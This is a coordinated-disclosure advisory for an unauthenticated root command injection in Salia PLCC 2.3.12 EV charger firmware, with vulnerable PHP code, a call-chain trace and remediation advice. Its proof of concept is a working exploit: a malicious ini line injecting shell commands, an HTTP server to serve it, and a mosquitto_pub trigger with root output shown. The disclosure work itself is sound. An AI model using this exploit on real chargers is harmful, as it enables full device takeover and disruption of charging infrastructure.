# [CVE-TBD] eCharge Hardy Barth Salia PLCC 2.3.12 OS Command Injection

## VulDB Submission Fields

- Vendor: eCharge Hardy Barth
- Product: Salia PLCC
- Version or Commit: 2.3.12
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/echarge-salia-plcc/02-remoteini-import-command-injection
- Description:

```
An OS command injection vulnerability was discovered in eCharge Hardy Barth Salia PLCC firmware v2.3.12. The configuration-import handler /srv/salia/usb-mount.php parses a line-oriented ini file and passes the value of commands such as ifup, ifdown, setdate, settime and curl to shell_exec() without sanitization, for example shell_exec('ifconfig '.$c2.' up'). The ini file can be supplied remotely: the unauthenticated MQTT topic port0/salia/remoteini downloads an attacker-chosen URL to /tmp/salia.ini and starts php-cgi /srv/salia/usb-mount.php as root. Reproduction: serve an ini file containing 'ifup:br0; id > /tmp/usb_rce.txt; :' over HTTP, publish the URL to port0/salia/remoteini with mosquitto_pub, and read /tmp/usb_rce.txt, which contains uid=0(root). The same feature also performs privileged actions such as enabling root SSH login and factory reset without authentication. Proposed CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (9.8).
```

---

## Technical Disclosure

### Summary

The Salia PLCC supports configuration import from an ini file (USB stick or remote URL). The parser executes commands from the file as root and interpolates their values into shell command lines without quoting. An unauthenticated MQTT client can point the device at an attacker-controlled ini file through the `port0/salia/remoteini` topic, resulting in root command execution.

### Affected Product and Firmware

- Vendor: eCharge Hardy Barth GmbH
- Product: Salia PLCC (I2SE Tarragon platform)
- Firmware: 2.3.12, build `2.3_pre12_20241218` (2024-12-18)
- Components: `/srv/salia/mqtt.php`, `/srv/salia/usb-mount.php`

### Vulnerability Details and Root Cause

The remote ini handler in `mqtt.php`:

```php
if ($topic=="port0/salia/remoteini") {
    exec('wget '.trim($msg).' -O /tmp/salia.ini -q');
    exec('php-cgi -q /srv/salia/usb-mount.php /tmp/salia.ini /tmp >/dev/null 2>/dev/null &');
    return;
}
```

`usb-mount.php` parses each non-comment line as `command:value` and calls
`command_x(strtolower(trim($cmd)), trim($value))`. The dispatcher contains:

```php
if ($c1=="ifup") {
    shell_exec('ifconfig '.$c2.' up >/dev/null 2>/dev/null');
}
if ($c1=="ifdown") {
    shell_exec('ifconfig '.$c2.' down >/dev/null 2>/dev/null');
}
if ($c1=="setdate") {
    shell_exec('date -s "'.$c2.'" >/dev/null');
}
if ($c1=="curl") {
    $s = 'curl -X PUT -d '."'".'{"'.$c2topic.'":"'.$c2msg.'"}'."' ".$c2addr." >/dev/null 2>/dev/null";
    shell_exec($s);
}
```

`$c2` is taken verbatim from the ini file, so `;`, `$( )`, backticks and `|` are
interpreted by `/bin/sh`. `mqtt.php` runs as root from `/etc/rc.local`, and the
imported script is executed as root as well.

### Vulnerable Component / Function / Call Chain

```
anonymous MQTT publish (TCP 1883 / WS 9001 / HTTP /mqtt)
  -> mqtt.php mqtt_salia("port0/salia/remoteini", url)
  -> exec('wget <url> -O /tmp/salia.ini')
  -> exec('php-cgi -q /srv/salia/usb-mount.php /tmp/salia.ini /tmp')   (root)
  -> command_x("ifup", "br0; id > /tmp/usb_rce.txt; :")
  -> shell_exec('ifconfig br0; id > /tmp/usb_rce.txt; : up')
  -> root command execution
```

The dispatcher also supports `permitrootlogin` (enables root SSH login), `reset`
(factory reset), `localip` (network reconfiguration) and `factoryreset`, all
reachable through the same unauthenticated import path.

### Authentication Requirements and Attack Conditions

- No credentials; the MQTT broker allows anonymous access and `/mqtt` is proxied without auth.
- The attacker must serve the ini file over HTTP(S) and be reachable from the device.
- No user interaction and no prior state are required.

### Proof of Concept and Reproduction

1. Create `evil.ini`:

```
ifup:br0; id > /tmp/usb_rce.txt; :
```

2. Serve it:

```bash
python3 -m http.server 8001
```

3. Trigger the import (no credentials):

```bash
mosquitto_pub -h <host> -p 1883 \
  -t 'port0/salia/remoteini' \
  -m 'http://<attacker>:8001/evil.ini'
```

4. Read the result on the device:

```bash
cat /tmp/usb_rce.txt
uid=0(root) gid=0(root) groups=0(root)
```

A ready-to-run script is in `poc.sh`.

### Observed Results and Evidence

In an isolated rehost of the 2.3.12 rootfs with the firmware's own Mosquitto, `mqtt.php` and `usb-mount.php`:

```
http server log:
127.0.0.1 - - [...] "GET /evil.ini HTTP/1.1" 200 -

downloaded /tmp/finished_salia.ini:
ifup:br0; id > /tmp/usb_rce.txt; :

/tmp/usb_rce.txt:
uid=0(root) gid=0(root) groups=0(root)
```

The same payload executed manually with the firmware's own `php-cgi` produced the same result,
confirming that the injection is in the ini parser and not in the `wget` URL.

### Security Impact

- Arbitrary command execution as root.
- The same unauthenticated import path can enable root SSH login, perform a factory reset or change
  the network configuration.
- Full device compromise; impact on charging availability and configuration integrity.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS 3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (9.8)

### Related CVEs / Novelty Analysis

- CVE-2025-5873 and CVE-2025-10371 cover upload/file-write issues; CVE-2025-48417 covers a hard-coded
  TLS key.
- The MQTT command injection in the `updatefirmwareurl` handler (see
  `01-mqtt-updatefirmwareurl-command-injection`) is a different sink in a different file;
  escaping that URL does not fix the ini parser, and sanitizing the ini values does not fix
  the update handler.
- No public CVE was found for `usb-mount.php` or the `remoteini` import path.

### Suggested Remediation

- Do not execute commands from an imported file as root. Validate each command and argument against a
  strict allow-list and use `escapeshellarg()` for interface names and dates.
- Require authentication and integrity protection (signature) for remote configuration import.
- Remove or disable the `remoteini` MQTT topic unless it is explicitly enabled and authenticated.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested
(`CVE-TBD`). This directory is the public advisory.
